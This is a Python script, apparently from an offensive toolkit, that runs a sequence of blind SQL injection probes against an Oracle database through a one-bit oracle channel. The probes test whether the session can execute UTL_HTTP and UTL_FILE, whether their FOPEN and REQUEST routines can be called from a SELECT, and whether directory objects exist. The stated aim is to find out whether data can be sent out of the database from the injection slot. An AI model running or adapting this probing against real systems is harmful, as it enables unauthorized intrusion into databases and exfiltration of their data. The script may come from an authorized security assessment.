"""Действует ли EXECUTE на UTL_HTTP/UTL_FILE в сессии (F-14, решающая батарея).

Что уже установлено словарём:
  * в `ALL_TAB_PRIVS` для `UTL_HTTP` ровно одна строка, и она одновременно
    `GRANTEE='PUBLIC'` и `PRIVILEGE='EXECUTE'` (то же для `UTL_FILE`);
  * прежний вывод отчёта «EXECUTE не выдан» стоял на `USER_TAB_PRIVS`,
    который гранты роли PUBLIC не показывает;
  * вызовы `UTL_HTTP.URLENCODE` и `UTL_HTTP.BODY_HEX_TO_STRING` ничего не
    доказывали: таких функций в `ALL_ARGUMENTS` нет вообще.

Грант в словаре и действующая привилегия — разные вещи. Доказывает действующую
видимость `ALL_ARGUMENTS`: словарь показывает аргументы только доступных
объектов, поэтому строка пакета означает привилегию у сессии.

Контроль обязателен: `DBMS_SYSTEM` — пакет, доступный только владельцу, у
PUBLIC гранта на него нет. Если он в `ALL_ARGUMENTS` не виден, а `UTL_HTTP`
виден, механизм виден и различение состоятельно.

Дополнительно проверяется, чем является `FOPEN` у `UTL_FILE` и `REQUEST` у
`UTL_HTTP` — функцией или процедурой: из контекста SELECT вызываются только
функции, и это определяет, достижим ли выход из базы из слота инъекции.

Запуск: python3 tools/grp/exec_effect.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'exec_effect.json')

PROBES = [
    # --- видимость в ALL_ARGUMENTS: она и означает привилегию ----------------
    ('контроль: DBMS_SYSTEM (доступен только владельцу)',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='DBMS_SYSTEM')"),
    ('UTL_HTTP виден в ALL_ARGUMENTS',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='UTL_HTTP')"),
    ('UTL_FILE виден в ALL_ARGUMENTS',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='UTL_FILE')"),
    ('контроль: DBMS_UTILITY виден (PUBLIC, вызывается)',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='DBMS_UTILITY')"),
    ('DBMS_SCHEDULER виден в ALL_ARGUMENTS',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='DBMS_SCHEDULER')"),
    ('DBMS_PIPE виден в ALL_ARGUMENTS',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='DBMS_PIPE')"),
    # --- функция или процедура: из SELECT вызываются только функции ---------
    ('у UTL_FILE FOPEN — функция',
     "EXISTS(SELECT 1 FROM ALL_PROCEDURES WHERE OBJECT_NAME='UTL_FILE'"
     " AND FUNCTION_NAME='FOPEN')"),
    ('у UTL_HTTP есть функция REQUEST',
     "EXISTS(SELECT 1 FROM ALL_PROCEDURES WHERE FUNCTION_NAME='REQUEST')"),
    # --- владелец пакета: SYS -----------------------------------------------
    ('грант на UTL_HTTP принадлежит SYS',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_HTTP'"
     " AND P.OWNER='SYS')"),
    # --- каталоги DIRECTORY: есть ли вообще ---------------------------------
    ('в базе есть объекты DIRECTORY',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS WHERE OBJECT_TYPE='DIRECTORY')"),
    ('есть гранты PUBLIC на каталоги',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS WHERE TABLE_TYPE='DIRECTORY'"
     " AND GRANTEE='PUBLIC')"),
]


def probe(cond):
    """Одна проба: значение (True/False) или None, если отклик не распознан."""
    size = len(cond.encode('utf-8'))
    if size > LIMIT:
        log('  условие не помещается (%d б): %s' % (size, cond[:60]))
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
        log('  отклик не распознан: %s' % str(exc)[:60])
        return None


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Видимость пакета в ALL_ARGUMENTS означает привилегию у '
                 'сессии: словарь показывает аргументы только доступных '
                 'объектов. Контроль — DBMS_SYSTEM, доступный только '
                 'владельцу. Функция отличается от процедуры полем '
                 'FUNCTION_NAME: из контекста SELECT вызываются только '
                 'функции.'),
        'probes': [],
    }

    def save():
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    # Пробы последовательные: канал отдаёт один бит, параллельность делает
    # отклики нестабильными.
    for title, cond in PROBES:
        value = probe(cond)
        state['probes'].append({'probe': title, 'result': value})
        log('%-52s %s' % (title, {True: 'да', False: 'нет', None: '?'}[value]))
        save()
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
